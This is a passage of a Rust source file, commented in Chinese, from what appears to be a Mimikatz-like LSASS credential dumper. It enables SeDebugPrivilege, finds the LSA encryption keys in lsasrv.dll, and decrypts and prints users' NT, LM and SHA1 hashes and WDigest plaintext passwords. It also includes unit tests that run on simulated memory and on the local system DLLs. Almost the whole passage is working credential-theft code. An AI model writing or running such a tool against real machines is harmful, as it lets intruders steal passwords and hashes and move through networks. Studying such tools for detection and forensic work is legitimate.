            session.msv = keys.iter().flat_map(|(keys, _)| msv_credentials(&read, session, keys, build, &mut report.cfb_votes)).collect();
        }
        if let (Some(bits), Some((keys, _))) = (report.cfb_votes.winner(), keys.as_mut()) {
            keys.aes_cfb_bits = bits;
        }
        let votes = report.cfb_votes;
        if votes.bits8 > 0 {
            report.notes.push(format!(
                "AES-CFB 反馈位宽校验：128 位 {} 条 / 8 位 {} 条；本机 lsass 实际使用 {} 位",
                votes.bits128, votes.bits8, votes.winner().unwrap_or(128)
            ));
        }
        if votes.failed > 0 {
            report.notes.push(format!("{} 条 msv1_0 凭据的解密结果未通过结构校验", votes.failed));
        }
    }
    report.sessions = sessions;

    // 4. WDigest 明文缓存
    if stage.wants_wdigest() {
        match keys.as_ref() {
            None => report.notes.push("缺少 LSA 密钥，不解析 WDigest 凭据".to_string()),
            Some((keys, _)) => {
                // 反馈位宽由 msv1_0 凭据的结构校验判定；只跑 wdigest 阶段时没有判据，沿用默认值
                if report.cfb_votes.winner().is_none() {
                    report.notes.push(format!(
                        "AES-CFB 反馈位宽未经 msv1_0 凭据校验，按默认 {} 位处理；口令若为乱码请运行 `lsass all`",
                        keys.aes_cfb_bits
                    ));
                }
                let list = pick("wdigest.dll").ok_or_else(|| "lsass 的模块列表中未找到 wdigest.dll".to_string()).and_then(|wdigest| {
                    locate(&read, &wdigest, |image| {
                        wdigest_list_va(&read, wdigest.base, image)
                            .ok_or_else(|| "wdigest.dll 中未能定位有效的 l_LogSessList（特征码未命中，或链表首节点未通过结构校验）".to_string())
                    })
                    .map(|(list_va, _)| list_va)
                });
                match list {
                    Ok(list_va) => {
                        report.wdigest = wdigest_credentials(&read, list_va, keys);
                        // 明文缓存未开启时 WDigest 仍会登记登录会话，只是不保存口令
                        if report.wdigest.iter().all(|credential| credential.password == WdigestPassword::NotCached) {
                            report.notes.push(format!(
                                "WDigest 的 {} 个条目都没有缓存口令：明文缓存未开启（需 UseLogonCredential=1 且重新登录）",
                                report.wdigest.len()
                            ));
                        }
                    }
                    Err(error) => report.notes.push(format!("WDigest 凭据解析失败：{error}")),
                }
            }
        }
    }
    Ok(report)
}

impl LsassReport {
    /// 输出分析结果；`verbose` 时额外打印模块路径、关键地址与结构偏移。
    pub fn print(&self, verbose: bool) {
        let rule = "=".repeat(78);
        println!("{rule}");
        println!(
            " lsass.exe  PID={}  EPROCESS={:#x}  DTB={:#x}  Build={}",
            self.pid,
            self.eprocess_va,
            self.directory_table_base,
            self.build.map_or("?".to_string(), |build| build.to_string())
        );
        if verbose {
            if let Some(peb) = self.peb_va {
                println!(" PEB={peb:#x}");
            }
        }
        println!("{rule}");

        if !self.modules.is_empty() {
            println!("[+] 凭据相关模块:");
            for module in &self.modules {
                println!("      {:<14} base={:#x} size={:#x}  {}", module.base_name, module.base, module.size, module.full_name);
            }
        }

        if let Some((keys, location)) = &self.keys {
            println!("[+] LSA 密钥  (特征: {}; 来源: {})", location.signature, location.source);
            println!("      IV       : {} ({} 字节)", hex(&keys.iv), keys.iv.len());
            println!("      3DES key : {} ({} 字节)", hex(&keys.des_key), keys.des_key.len());
            println!("      AES key  : {} ({} 字节)", hex(&keys.aes_key), keys.aes_key.len());
            if verbose {
                println!("      IV@{:#x}  h3DesKey@{:#x}  hAesKey@{:#x}", location.iv_va, location.des_key_va, location.aes_key_va);
            }
        }

        if let Some(list) = &self.logon_list {
            println!("[+] LogonSessionList @ {:#x}  (count={}; 特征: {}; 来源: {})", list.list_ptr, list.count, list.signature, list.source);
            println!("[+] 会话结构布局: {}  (匹配 {}/{} 个节点)", list.layout.label, list.matched, list.total);
            if verbose {
                let layout = &list.layout;
                println!(
                    "      UserName=+{:#x} Domain=+{:#x} LogonType=+{:#x} Session=+{:#x} LogonServer=+{:#x} Credentials=+{:#x}",
                    layout.user, layout.domain, layout.logon_type, layout.session, layout.logon_server, layout.credentials
                );
            }
        }

        for (index, session) in self.sessions.iter().enumerate() {
            if index > 0 {
                println!();
            }
            print_session(session, verbose);
        }
        if !self.wdigest.is_empty() {
            print_wdigest(&self.wdigest);
        }
        for note in &self.notes {
            println!("[!] {note}");
        }
        println!("{rule}");
    }
}

fn print_session(session: &LogonSession, verbose: bool) {
    println!("Authentication Id : {:08x};{:08x}", session.logon_id >> 32, session.logon_id as u32);
    println!("Logon Type       : {}", logon_type_name(session.logon_type));
    println!("Session          : {}", session.session_id);
    println!("User Name        : {}", session.user);
    println!("Domain           : {}", session.domain);
    if !session.logon_server.is_empty() {
        println!("Logon Server     : {}", session.logon_server);
    }
    if session.logon_time != 0 {
        println!("Logon Time       : {} (UTC)", filetime_to_string(session.logon_time));
    }
    for credential in &session.msv {
        let detail = match (credential.iso, verbose) {
            (true, _) => " (ISO 隔离模式)".to_string(),
            (false, true) => format!(" 凭据布局 {}", credential.layout),
            (false, false) => String::new(),
        };
        println!("    msv1_0 [{:08x}]{detail}", credential.package_id);
        for (label, hash) in [("NT   ", &credential.nt_hash), ("LM   ", &credential.lm_hash), ("SHA1 ", &credential.sha1_hash), ("DPAPI", &credential.dpapi_blob)] {
            if let Some(hash) = hash {
                println!("      {label}: {}", hex(hash));
            }
        }
        if credential.iso {
            println!("      -- 由 Credential Guard / LSA 隔离模式加密，需安全内核密钥");
        } else if credential.unverified {
            println!("      -- 解密结果未通过结构校验，以上哈希可能不可信");
        }
    }
}

fn print_wdigest(credentials: &[WDigestCredential]) {
    println!("[+] WDigest 缓存 ({} 条):", credentials.len());
    for credential in credentials {
        println!("      {}\\{}", credential.domain, credential.user);
        let password = match &credential.password {
            WdigestPassword::NotCached => "(未缓存：该会话没有保存口令)".to_string(),
            WdigestPassword::Decrypted(password) => password.clone(),
            WdigestPassword::Failed(error) => format!("(解密失败：{error})"),
        };
        println!("      Password: {password}");
    }
}

fn hex(data: &[u8]) -> String {
    data.iter().map(|byte| format!("{byte:02x}")).collect()
}

fn logon_type_name(logon_type: u32) -> String {
    LOGON_TYPES.split('/').nth(logon_type as usize).map_or_else(|| format!("Type({logon_type})"), str::to_string)
}

/// `FILETIME`（1601-01-01 起的 100ns 计数）转 UTC 时间字符串。
fn filetime_to_string(filetime: u64) -> String {
    // 1601-01-01 到 1970-01-01 的秒数
    const UNIX_OFFSET: i64 = 11_644_473_600;
    let seconds = (filetime / 10_000_000) as i64 - UNIX_OFFSET;
    let (year, month, day) = civil_from_days(seconds.div_euclid(86_400));
    let time_of_day = seconds.rem_euclid(86_400);
    format!("{year:04}-{month:02}-{day:02} {:02}:{:02}:{:02}", time_of_day / 3600, time_of_day % 3600 / 60, time_of_day % 60)
}

/// 自 1970-01-01 起的天数转公历日期（Howard Hinnant 的 `civil_from_days`）。
fn civil_from_days(days: i64) -> (i64, u32, u32) {
    let z = days + 719_468;
    let era = if z >= 0 { z } else { z - 146_096 } / 146_097;
    let day_of_era = (z - era * 146_097) as u64;
    let year_of_era = (day_of_era - day_of_era / 1460 + day_of_era / 36_524 - day_of_era / 146_096) / 365;
    let year = year_of_era as i64 + era * 400;
    let day_of_year = day_of_era - (365 * year_of_era + year_of_era / 4 - year_of_era / 100);
    let mp = (5 * day_of_year + 2) / 153;
    let month = if mp < 10 { mp + 3 } else { mp - 9 } as u32;
    (if month <= 2 { year + 1 } else { year }, month, (day_of_year - (153 * mp + 2) / 5 + 1) as u32)
}

#[repr(C)]
struct OsVersionInfoW {
    size: u32,
    major_version: u32,
    minor_version: u32,
    build_number: u32,
    platform_id: u32,
    csd_version: [u16; 128],
}

#[link(name = "ntdll")]
unsafe extern "system" {
    fn RtlGetVersion(version_info: *mut OsVersionInfoW) -> i32;
    fn RtlAdjustPrivilege(privilege: u32, enable: u8, current_thread: u8, enabled: *mut u8) -> i32;
}

fn os_build_number() -> Option<u32> {
    let mut info = OsVersionInfoW {
        size: size_of::<OsVersionInfoW>() as u32,
        major_version: 0,
        minor_version: 0,
        build_number: 0,
        platform_id: 0,
        csd_version: [0; 128],
    };
    (unsafe { RtlGetVersion(&mut info) } >= 0).then_some(info.build_number)
}

/// 启用 `SeDebugPrivilege`。
fn enable_debug_privilege() -> Result<(), String> {
    let status = unsafe { RtlAdjustPrivilege(20 /* SE_DEBUG_PRIVILEGE */, 1, 0, &mut 0) };
    if status >= 0 {
        Ok(())
    } else {
        Err(format!("启用 SeDebugPrivilege 失败 (NTSTATUS: {:#010x})", status as u32))
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    // NIST SP 800-38A F.3.13 CFB128-AES128.Encrypt，以及同一密钥/IV/明文的 CFB8 结果
    const AES_KEY: [u8; 16] = [0x2b, 0x7e, 0x15, 0x16, 0x28, 0xae, 0xd2, 0xa6, 0xab, 0xf7, 0x15, 0x88, 0x09, 0xcf, 0x4f, 0x3c];
    const AES_IV: [u8; 16] = [0x00, 0x01, 0x02, 0x03, 0x04, 0x05, 0x06, 0x07, 0x08, 0x09, 0x0a, 0x0b, 0x0c, 0x0d, 0x0e, 0x0f];
    const AES_PLAIN: [u8; 16] = [0x6b, 0xc1, 0xbe, 0xe2, 0x2e, 0x40, 0x9f, 0x96, 0xe9, 0x3d, 0x7e, 0x11, 0x73, 0x93, 0x17, 0x2a];
    const AES_CFB128: [u8; 16] = [0x3b, 0x3f, 0xd9, 0x2e, 0xb7, 0x2d, 0xad, 0x20, 0x33, 0x34, 0x49, 0xf8, 0xe8, 0x3c, 0xfb, 0x4a];
    const AES_CFB8: [u8; 16] = [0x3b, 0x79, 0x42, 0x4c, 0x9c, 0x0d, 0xd4, 0x36, 0xba, 0xce, 0x9e, 0x0e, 0xd4, 0x58, 0x6a, 0x4f];

    fn test_keys() -> LsaKeys {
        LsaKeys { iv: vec![0xA5; 16], des_key: vec![0x5A; 24], aes_key: AES_KEY.to_vec(), ..Default::default() }
    }

    #[test]
    fn test_crypto_known_answers() {
        assert_eq!(aes_cfb_crypt(&AES_KEY, &AES_IV, &AES_CFB128, 128, false).unwrap(), AES_PLAIN);
        assert_eq!(aes_cfb_crypt(&AES_KEY, &AES_IV, &AES_PLAIN, 128, true).unwrap(), AES_CFB128);
        assert_ne!(aes_cfb_crypt(&AES_KEY, &AES_IV, &AES_CFB8, 128, false).unwrap(), AES_PLAIN);
        assert_eq!(aes_cfb_crypt(&AES_KEY, &AES_IV, &AES_CFB8, 8, false).unwrap(), AES_PLAIN);
        assert_eq!(aes_cfb_crypt(&AES_KEY, &AES_IV, &AES_PLAIN, 8, true).unwrap(), AES_CFB8);
        // 3DES(K,K,K)-CBC 等价于单 DES-CBC：经典 DES 向量 key=133457799BBCDFF1，0123456789ABCDEF -> 85E813540F0AB405
        let des_key = [0x13, 0x34, 0x57, 0x79, 0x9b, 0xbc, 0xdf, 0xf1];
        let mut keys = test_keys();
        keys.des_key = [des_key.as_slice(), des_key.as_slice(), des_key.as_slice()].concat();
        keys.iv = vec![0; 16];
        assert_eq!(keys.unprotect(&[0x85, 0xe8, 0x13, 0x54, 0x0f, 0x0a, 0xb4, 0x05]).unwrap(), [0x01, 0x23, 0x45, 0x67, 0x89, 0xab, 0xcd, 0xef]);
    }

    /// 以 `(地址, 数据)` 区段模拟内存；未映射处读出 0。
    struct FakeMem {
        regions: Vec<(u64, Vec<u8>)>,
        next: u64,
    }

    impl FakeMem {
        fn new() -> Self {
            Self { regions: Vec::new(), next: 0x1_0000 }
        }

        fn alloc(&mut self, data: &[u8]) -> u64 {
            let va = self.next;
            self.next += 0x1000;
            self.regions.push((va, data.to_vec()));
            va
        }

        fn place(&mut self, va: u64, data: &[u8]) {
            self.regions.retain(|(base, _)| *base != va);
            self.regions.push((va, data.to_vec()));
        }

        fn alloc_string(&mut self, text: &str) -> Ustr {
            let bytes: Vec<u8> = text.encode_utf16().flat_map(|unit| unit.to_le_bytes()).collect();
            Ustr { length: bytes.len() as u16, maximum_length: bytes.len() as u16, buffer: self.alloc(&bytes) }
        }

        fn reader(&self) -> impl Fn(u64, usize) -> Option<Vec<u8>> + '_ {
            move |va, size| {
                let mut out = Vec::with_capacity(size);
                let mut offset = 0;
                while offset < size {
                    let addr = va + offset as u64;
                    match self.regions.iter().find(|(base, data)| addr >= *base && addr < *base + data.len() as u64) {
                        Some((base, data)) => {
                            let start = (addr - base) as usize;
                            let chunk = (data.len() - start).min(size - offset);
                            out.extend_from_slice(&data[start..start + chunk]);
                            offset += chunk;
                        }
                        None => {
                            out.push(0);
                            offset += 1;
                        }
                    }
                }
                Some(out)
            }
        }
    }

    fn put_ustr(buf: &mut [u8], offset: usize, value: &Ustr) {
        buf[offset..offset + 2].copy_from_slice(&value.length.to_le_bytes());
        buf[offset + 2..offset + 4].copy_from_slice(&value.maximum_length.to_le_bytes());
        buf[offset + 8..offset + 16].copy_from_slice(&value.buffer.to_le_bytes());
    }

    const EMPTY_USTR: Ustr = Ustr { length: 0, maximum_length: 0, buffer: 0 };

    /// 按给定布局填充一个登录会话结构（`LogonType` 之外的未知字段保持为 0）。
    fn fill_session(layout: &SessionLayout, logon_type: u32, credentials: u64) -> Vec<u8> {
        let mut buf = vec![0u8; SESSION_READ_SIZE];
        let head = 0x2_0000u64;
        buf[0..8].copy_from_slice(&head.to_le_bytes());
        buf[8..16].copy_from_slice(&head.to_le_bytes());
        buf[layout.luid..layout.luid + 8].copy_from_slice(&0x3E7u64.to_le_bytes());
        put_ustr(&mut buf, layout.user, &Ustr { length: 12, maximum_length: 14, buffer: 0x1_0000 });
        put_ustr(&mut buf, layout.domain, &Ustr { length: 14, maximum_length: 16, buffer: 0x1_1000 });
        buf[layout.logon_type..layout.logon_type + 4].copy_from_slice(&logon_type.to_le_bytes());
        buf[layout.session..layout.session + 4].copy_from_slice(&1u32.to_le_bytes());
        buf[layout.logon_time..layout.logon_time + 8].copy_from_slice(&133_801_632_000_000_000u64.to_le_bytes());
        put_ustr(&mut buf, layout.logon_server, &EMPTY_USTR);
        buf[layout.credentials..layout.credentials + 8].copy_from_slice(&credentials.to_le_bytes());
        buf
    }

    #[test]
    fn test_session_layout_per_build() {
        // (布局下标, 该布局对应的 build 号)
        for (index, build) in [(0usize, 26300u32), (1, 26100), (2, 22631), (3, 9200), (4, 7601), (5, 7601), (6, 6002), (7, 3790)] {
            let layout = SESSION_LAYOUTS[index];
            let buffers: Vec<Vec<u8>> = (0..4).map(|n| fill_session(&layout, 2 + (n % 3) as u32, 0x3_0000)).collect();
            let selected = select_session_layout(&buffers, build).unwrap();
            assert_eq!(
                (selected.user, selected.domain, selected.logon_type, selected.credentials),
                (layout.user, layout.domain, layout.logon_type, layout.credentials),
                "layout {index} / build {build}"
            );
        }
        assert!(select_session_layout(&[vec![0u8; SESSION_READ_SIZE]], 26300).is_none());
    }

    #[test]
    fn test_session_layout_falls_back_to_detection_for_unknown_build() {
        // 表外的新构建：假设在 25H2 布局的基础上又多出一个指针字段
        let layout = SessionLayout {
            label: LAYOUT_DETECTED_LABEL,
            luid: 0x70,
            user: 0xB0,
            domain: 0xC0,
            logon_type: 0xF8,
            session: 0x108,
            logon_time: 0x110,
            logon_server: 0x118,
            credentials: 0x128,
        };
        let buffers: Vec<Vec<u8>> = (0..3).map(|_| fill_session(&layout, 10, 0x3_0000)).collect();
        assert!(SESSION_LAYOUTS.iter().all(|known| !known.matches(&buffers[0])), "该布局不应与任何已知布局重合");
        let selected = select_session_layout(&buffers, 26300).unwrap();
        assert_eq!(selected.label, LAYOUT_DETECTED_LABEL);
        assert_eq!((selected.user, selected.logon_type, selected.credentials), (0xB0, 0xF8, 0x128));
    }

    #[test]
    fn test_lsa_keys_follow_bcrypt_handles() {
        // KIWI_BCRYPT_HANDLE_KEY：size、tag、hAlgorithm、key、unk0
        fn handle(mem: &mut FakeMem, key_object: u64) -> u64 {
            let mut handle = vec![0u8; 0x20];
            handle[4..8].copy_from_slice(b"RUUU");
            handle[16..24].copy_from_slice(&key_object.to_le_bytes());
            mem.alloc(&handle)
        }
        // KIWI_BCRYPT_KEY81：标签与 hardkey（cbSecret + 密钥数据，位于 +0x38）
        fn key_object(mem: &mut FakeMem, tag: &[u8; 4], secret: &[u8]) -> u64 {
            let mut object = vec![0u8; 0x80];
            object[4..8].copy_from_slice(tag);
            object[0x38..0x3C].copy_from_slice(&(secret.len() as u32).to_le_bytes());
            object[0x3C..0x3C + secret.len()].copy_from_slice(secret);
            mem.alloc(&object)
        }

        let (aes_secret, des_secret) = ([0x11u8; 16], [0x22u8; 24]);
        let mut mem = FakeMem::new();
        let handle_to = |mem: &mut FakeMem, tag: &[u8; 4], secret: &[u8]| {
            let key_object = key_object(mem, tag, secret);
            handle(mem, key_object)
        };
        let aes_handle = handle_to(&mut mem, b"KSSM", &aes_secret);
        let des_handle = handle_to(&mut mem, b"KSSM", &des_secret);
        let reversed_tag = handle_to(&mut mem, b"MSSK", &aes_secret);
        let odd_length = handle_to(&mut mem, b"KSSM", &[0x33u8; 20]);

        // 合成 lsasrv 映像：.text 放特征码与三处 disp32，.data 放 IV / hAesKey / h3DesKey
        let base = 0x0000_7FFB_0000_0000u64;
        let (signature, iv_rva, aes_rva, des_rva) = (0x1120usize, 0x2100usize, 0x2110usize, 0x2118usize);
        let mut image = PeImage {
            data: vec![0u8; 0x4000],
            sections: vec![
                PeSection { va: 0x1000, size: 0x1000, raw: (0, 0), flags: IMAGE_SCN_MEM_EXECUTE },
                PeSection { va: 0x2000, size: 0x1000, raw: (0, 0), flags: IMAGE_SCN_MEM_WRITE },
            ],
        };
        image.data[signature..signature + PAT_LSA_WN10.len()].copy_from_slice(PAT_LSA_WN10);
        for (offset, target) in [(71i32, iv_rva), (-89, des_rva), (16, aes_rva)] {
            let disp_at = (signature as i32 + offset) as usize;
            image.data[disp_at..disp_at + 4].copy_from_slice(&(target as i32 - (disp_at as i32 + 4)).to_le_bytes());
        }
        let mut globals = vec![0u8; 0x20];
        globals[..16].copy_from_slice(&[0xA5; 16]);
        globals[0x10..0x18].copy_from_slice(&aes_handle.to_le_bytes());
        globals[0x18..0x20].copy_from_slice(&des_handle.to_le_bytes());
        mem.place(base + iv_rva as u64, &globals);
        mem.place(base + 0x2130, &reversed_tag.to_le_bytes());
        mem.place(base + 0x2138, &odd_length.to_le_bytes());

        let read = mem.reader();
        assert_eq!(lsa_key_references(base, &image).len(), 1);
        let (keys, location) = find_lsa_keys(&read, base, &image).unwrap();
        assert_eq!(location.signature, "Win11 22H2+ / 24H2+");
        assert_eq!(
            (location.iv_va - base, location.aes_key_va - base, location.des_key_va - base),
            (iv_rva as u64, aes_rva as u64, des_rva as u64)
        );
        assert_eq!((keys.iv, keys.aes_key, keys.des_key), (vec![0xA5; 16], aes_secret.to_vec(), des_secret.to_vec()));
        // 字节序写反的标签不是合法的密钥对象；密钥长度不在算法允许范围内时同样拒绝
        assert!(bcrypt_key(&read, base + 0x2130, &AES_KEY_LENGTHS).is_none());
        assert!(bcrypt_key(&read, base + 0x2138, &AES_KEY_LENGTHS).is_none());
    }

    #[test]
    fn test_msv_primary_credential() {
        // (加密时的反馈位宽, 期望的计票结果: 128 位票数 / 8 位票数 / 校验失败数)
        for (bits, votes) in [(128usize, (1, 0, 0)), (8, (0, 1, 0))] {
            let keys = test_keys();
            let (nt, sha) = ([0x11u8; 16], [0x22u8; 20]);
            // MSV1_0_PRIMARY_CREDENTIAL_26100：isNtOwfPassword=1、isShaOwPassword=1
            let mut plain = vec![0u8; 0x7A];
            plain[0x29] = 1;
            plain[0x2B] = 1;
            plain[0x46..0x56].copy_from_slice(&nt);
            plain[0x66..0x7A].copy_from_slice(&sha);
            let blob = aes_cfb_crypt(&keys.aes_key, &keys.iv, &plain, bits, true).unwrap();

            let mut mem = FakeMem::new();
            let mut primary = vec![0u8; 0x28];
            put_ustr(&mut primary, 0x08, &Ustr { length: 7, maximum_length: 8, buffer: mem.alloc(b"Primary") });
            put_ustr(&mut primary, 0x18, &Ustr { length: blob.len() as u16, maximum_length: blob.len() as u16, buffer: mem.alloc(&blob) });
            let mut credential = vec![0u8; 0x18];
            credential[0x10..0x18].copy_from_slice(&mem.alloc(&primary).to_le_bytes());
            let session = LogonSession {
                logon_id: 0,
                logon_type: 2,
                session_id: 1,
                logon_time: 0,
                user: "alice".to_string(),
                domain: "WONDERLAND".to_string(),
                logon_server: String::new(),
                credentials_ptr: mem.alloc(&credential),
                msv: Vec::new(),
            };

            let read = mem.reader();
            let mut counted = CfbVotes::default();
            let credentials = msv_credentials(&read, &session, &keys, 26300, &mut counted);
            assert_eq!(credentials.len(), 1, "CFB{bits}");
            assert_eq!(credentials[0].layout, "24H2+");
            assert_eq!(credentials[0].nt_hash.as_deref(), Some(&nt[..]));
            assert_eq!(credentials[0].lm_hash, None);
            assert_eq!(credentials[0].sha1_hash.as_deref(), Some(&sha[..]));
            assert!(!credentials[0].unverified, "CFB{bits} 应解出可信的结果");
            // 位宽由结构校验计票判定，得票的位宽随后用于 WDigest 的解密
            assert_eq!((counted.bits128, counted.bits8, counted.failed), votes, "CFB{bits}");
            assert_eq!(counted.winner(), Some(bits));
        }
    }

    #[test]
    fn test_wdigest_list() {
        let keys = test_keys();
        let mut mem = FakeMem::new();
        let list_va = 0x2_0000u64;
        // 条目 1：普通用户，口令缓冲区 MaximumLength 为 8 的倍数 -> lsasrv 走 3DES-CBC
        let password: Vec<u8> = "P@ssw0rd".encode_utf16().flat_map(|unit| unit.to_le_bytes()).collect();
        let encrypted = CngSymKey::new("3DES", "ChainingModeCBC", &keys.des_key).unwrap().encrypt_cbc(&keys.iv[..8], &password).unwrap();
        let mut entry1 = vec![0u8; 0x70];
        entry1[8..16].copy_from_slice(&list_va.to_le_bytes());
        put_ustr(&mut entry1, 0x30, &mem.alloc_string("bob"));
        put_ustr(&mut entry1, 0x40, &mem.alloc_string("CORP"));
        put_ustr(&mut entry1, 0x50, &Ustr { length: 16, maximum_length: 16, buffer: mem.alloc(&encrypted) });
        let entry1_va = mem.alloc(&entry1);
        // 条目 2：机器账户，口令为原始字节；MaximumLength 非 8 对齐 -> lsasrv 走 AES-CFB
        let machine_secret = [0xABu8; 20];
        let mut padded = machine_secret.to_vec();
        padded.extend_from_slice(&[0, 0]);
        let encrypted = aes_cfb_crypt(&keys.aes_key, &keys.iv, &padded, 128, true).unwrap();
        let mut entry2 = vec![0u8; 0x70];
        entry2[8..16].copy_from_slice(&entry1_va.to_le_bytes());
        put_ustr(&mut entry2, 0x30, &mem.alloc_string("WS01$"));
        put_ustr(&mut entry2, 0x40, &mem.alloc_string("CORP"));
        put_ustr(&mut entry2, 0x50, &Ustr { length: 20, maximum_length: 22, buffer: mem.alloc(&encrypted) });
        let entry2_va = mem.alloc(&entry2);
        // 条目 3：明文缓存未开启，只有用户名/域名
        let mut entry3 = vec![0u8; 0x70];
        entry3[8..16].copy_from_slice(&entry2_va.to_le_bytes());
        put_ustr(&mut entry3, 0x30, &mem.alloc_string("alice"));
        put_ustr(&mut entry3, 0x40, &mem.alloc_string("CORP"));
        let entry3_va = mem.alloc(&entry3);

        entry1[0..8].copy_from_slice(&entry2_va.to_le_bytes());
        entry2[0..8].copy_from_slice(&entry3_va.to_le_bytes());
        entry3[0..8].copy_from_slice(&list_va.to_le_bytes());
        mem.place(entry1_va, &entry1);
        mem.place(entry2_va, &entry2);
        mem.place(entry3_va, &entry3);
        let mut head = vec![0u8; 16];
        head[..8].copy_from_slice(&entry1_va.to_le_bytes());
        head[8..].copy_from_slice(&entry3_va.to_le_bytes());
        mem.place(list_va, &head);

        // 合成 wdigest 映像：.text 里的 `mov rbx,[rip+X]; lea rcx,[rip+X]` 指向 .data 中的链表头（base + 0x10000）
        let base = 0x1_0000u64;
        let mut image = PeImage {
            data: vec![0u8; 0x11000],
            sections: vec![
                PeSection { va: 0x1000, size: 0x1000, raw: (0, 0), flags: IMAGE_SCN_MEM_EXECUTE },
                PeSection { va: 0x10000, size: 0x1000, raw: (0, 0), flags: IMAGE_SCN_MEM_WRITE },
            ],
        };
        let at = 0x1120usize;
        image.data[at..at + 7].copy_from_slice(&[0x48, 0x8B, 0x1D, 0, 0, 0, 0]);
        image.data[at + 7..at + 14].copy_from_slice(&[0x48, 0x8D, 0x0D, 0, 0, 0, 0]);
        image.data[at + 3..at + 7].copy_from_slice(&(0x10000i32 - (at as i32 + 7)).to_le_bytes());
        image.data[at + 10..at + 14].copy_from_slice(&(0x10000i32 - (at as i32 + 14)).to_le_bytes());

        let read = mem.reader();
        assert_eq!(wdigest_list_va(&read, base, &image), Some(list_va));
        let credentials = wdigest_credentials(&read, list_va, &keys);
        assert_eq!(credentials.len(), 3);
        assert_eq!(credentials[0].password, WdigestPassword::Decrypted("P@ssw0rd".to_string()));
        assert_eq!(credentials[1].password, WdigestPassword::Decrypted(hex(&machine_secret)));
        assert_eq!(credentials[2].password, WdigestPassword::NotCached);
    }

    /// 读取本机 System32 下的 DLL，返回按节映射的映像及其 `TimeDateStamp`。
    fn local_dll(name: &str) -> Option<(PeImage, u32)> {
        let file = fs::read(PathBuf::from(std::env::var_os("SystemRoot")?).join("System32").join(name)).ok()?;
        Some((PeImage::from_file(&file).ok()?, read_u32_le(&file, read_u32_le(&file, 0x3C)? as usize + 8)?))
    }

    #[test]
    fn test_local_dll_signatures() {
        let Some((lsasrv, timestamp)) = local_dll("lsasrv.dll") else { return eprintln!("未找到 lsasrv.dll，跳过"); };
        let base = 0x0000_7FFB_0000_0000u64;
        let references = lsa_key_references(base, &lsasrv);
        let lists = logon_list_candidates(base, &lsasrv);
        assert_eq!(references.len(), 1, "真实 lsasrv.dll 上 LSA 密钥特征应恰好解析出一组引用");
        assert!(!lists.is_empty() && lists.iter().all(|&(list, count, _)| list != base && count != 0));
        // 已用反汇编逐条核对过的版本（build 26300.9974）：仅当文件未被更新时才断言精确 RVA
        if timestamp == 0x9861_2ECC {
            let [iv, des, aes] = references[0].0;
            assert_eq!((iv - base, des - base, aes - base), (0x1BD748, 0x1BD760, 0x1BD758));
            assert_eq!(lists, vec![(base + 0x1BD8E0, base + 0x1BE6F0, "Win11 24H2+")]);
        }

        let Some((wdigest, timestamp)) = local_dll("wdigest.dll") else { return eprintln!("未找到 wdigest.dll，跳过"); };
        let candidates = wdigest_list_candidates(base, &wdigest);
        assert!(!candidates.is_empty() && candidates.len() <= 16);
        if timestamp == 0x1BE3_526B {
            assert!(candidates.contains(&(base + 0x47D98)));
        }
    }

    #[test]
    fn test_small_helpers() {
        assert_eq!(filetime_to_string(133_801_632_000_000_000), "2025-01-01 00:00:00");
        assert_eq!(filetime_to_string(116_444_736_000_000_000), "1970-01-01 00:00:00");
        assert!(filetime_plausible(133_801_632_000_000_000) && filetime_plausible(0));
        assert!(!filetime_plausible(0xDEAD_BEEF_0000_0000));
        assert_eq!(logon_type_name(2), "Interactive");
        assert_eq!(logon_type_name(99), "Type(99)");
        assert!(Ustr { length: 12, maximum_length: 14, buffer: 0x1_0000 }.is_valid());
        assert!(EMPTY_USTR.is_valid());
        assert!(!Ustr { length: 16, maximum_length: 14, buffer: 0x1_0000 }.is_valid());
        assert!(!Ustr { length: 7, maximum_length: 14, buffer: 0x1_0000 }.is_valid());
        assert_eq!(utf16_to_string(&[b'a', 0, b'b', 0, 0, 0, b'c', 0]), "ab");
        // 非 ISO 凭据的密文长度即结构体大小，与 build 号无关地判定布局；长度无法识别（ISO 模式）时退回 build 号
        assert_eq!(select_primary_layout(0x7A, 0).min_build, 26100);
        assert_eq!(select_primary_layout(0x58, 26300).min_build, 0);
        assert_eq!(select_primary_layout(0x100, 19045).min_build, 14393);
        assert_eq!(select_primary_layout(0x100, 7601).min_build, 0);

        assert_eq!(LsassStage::parse(None), Ok(LsassStage::All));
        assert_eq!(LsassStage::parse(Some(" Msv ")), Ok(LsassStage::Msv));
        assert_eq!(LsassStage::parse(Some("wdigest")), Ok(LsassStage::Wdigest));
        assert!(LsassStage::parse(Some("kerberos")).is_err());
        assert!(LsassStage::Keys.wants_keys() && !LsassStage::Keys.wants_sessions());
        assert!(LsassStage::Msv.wants_keys() && LsassStage::Msv.wants_sessions() && !LsassStage::Msv.wants_wdigest());
    }
}
